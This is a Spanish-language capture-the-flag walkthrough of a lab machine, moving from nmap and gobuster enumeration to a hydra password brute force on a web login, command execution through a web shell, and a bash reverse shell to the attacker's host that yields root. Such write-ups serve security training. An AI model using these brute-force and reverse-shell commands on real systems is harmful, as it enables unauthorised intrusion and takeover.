<img width="851" alt="image" src="https://github.com/user-attachments/assets/b96f0fa7-87ce-4472-968f-cd156f27f2c0" />


Empezamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 192.168.1.172**


<img width="200" alt="image" src="https://github.com/user-attachments/assets/cc878ac0-19c1-453a-9403-b2b5471906bf" />


Ahora vamos al navegador para ver que hay en el puerto **8088**, aunque nos aparezca en blanco si vemos el código fuente vemos dos posibles claves encriptadas


<img width="640" alt="image" src="https://github.com/user-attachments/assets/8f0dbd27-a7d9-4a92-8bf1-f26d881b5020" />
<img width="606" alt="image" src="https://github.com/user-attachments/assets/091acdd1-9c19-4ba9-8237-703f0ec2af86" />

Desencriptamos el contenido con **echo "Q2FtcGFuYSBzb2JyZSBjYW1wYW5hCgpZIHNvYnJlIGNhbXBhbmEgdW5hCgpBc8OzbWF0ZSBhIGxhIHZlbnRhbmEKClZlcsOhcyBlbCBuacOxbyBlbiBsYSBjdW5hCg=="|base64 --decode**


<img width="472" alt="image" src="https://github.com/user-attachments/assets/2b5084cc-0f12-4972-aba9-bef32fedbc78" />


desencriptamos el segundo mensaje **echo "Q2FtcGFuYSBDYW1wYW5hIENhTXBBTkEgQ2FNcGFOYQo= "|base64 --decode**


<img width="466" alt="image" src="https://github.com/user-attachments/assets/99034225-1fd5-470a-9828-f2954ee6e8bd" />



Enumeramos con **gobuster dir -u http://192.168.1.172:8088 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip**



<img width="258" alt="image" src="https://github.com/user-attachments/assets/aa18d230-1871-4da4-b593-b98497827600" />


verificamos el contenido de **shell.php**


<img width="569" alt="image" src="https://github.com/user-attachments/assets/0a7ee008-22ee-49bd-b136-4a9ce88c53e2" />


Ahora realizamos un ataque de fuerza bruta, **hydra -l campana -P /usr/share/wordlists/rockyou.txt 192.168.1.172 -s 8088  http-post-form  "/shell.php:username=^USER^&password=^PASS^:Username or password invalid"**


<img width="476" alt="image" src="https://github.com/user-attachments/assets/12afbbd1-c2b3-4876-90d5-63c5b14ef948" />


Donde se nos habilita el boton para ejecutar comandos lo que haremos ahora realizaremos un **ls -la /opt** 


<img width="545" alt="image" src="https://github.com/user-attachments/assets/3aa251bf-1bf9-4252-8791-3eb4e95fe8ec" />


para ver el archivo **Webmin.txt** debemos de poner la ruta de la siguiente manera **cat /opt\CMS/ Webmin.txt**


<img width="350" alt="image" src="https://github.com/user-attachments/assets/e8a6c550-b80d-4705-b3e8-61336821b4f2" />


vemos el contenido del puerto **10000** descubriendo un webmail, donde usaremos el contenido del archivo anterior



<img width="691" alt="image" src="https://github.com/user-attachments/assets/c221201c-1345-4e09-922c-823b9d685e57" />


Una vez logeados veremos esta ventana


<img width="913" alt="image" src="https://github.com/user-attachments/assets/189a8b04-fcf4-444a-9d1f-ab58aef055dd" />


Nos dirigimos a **tool** en el menu de la izquierda y posteriormente a **command shell**


<img width="131" alt="image" src="https://github.com/user-attachments/assets/30df864b-ecad-4680-8ebc-677b462d3e70" />


Donde ejecutaremos el siguiente comandos **bash -c "bash -i >& /dev/tcp/192.168.1.151/1111 0>&1"**, quedando de la siguiente manera, pero antes de ejecutarlo ponemos nuestra máquina en escuccha con **nc -lvnp 1111**


<img width="159" alt="image" src="https://github.com/user-attachments/assets/60c0bc5f-acd8-4067-97f7-ccbf44099ec3" />
<img width="720" alt="image" src="https://github.com/user-attachments/assets/1397d9d7-f333-4732-a0b9-c370dc6a416c" />


Una vez ejecutado el comando vemos que nos logeamos como **root**


<img width="733" alt="image" src="https://github.com/user-attachments/assets/5ddf6962-57b3-40e9-aff4-15d5b3aa7cd7" />
<img width="337" alt="image" src="https://github.com/user-attachments/assets/1c917107-417d-4394-84bb-b4e44ba93cc5" />


Y ya somos root y si hacemos un **ls** ya tenemos la bandera de **root**


<img width="272" alt="image" src="https://github.com/user-attachments/assets/ca50300c-3568-4fe2-a0d1-dba4c967eb99" />


y en **home/bob** ya tenemos la bandera de **user.txt**


<img width="374" alt="image" src="https://github.com/user-attachments/assets/49bc72c8-17c1-4255-933b-5668b965e520" />















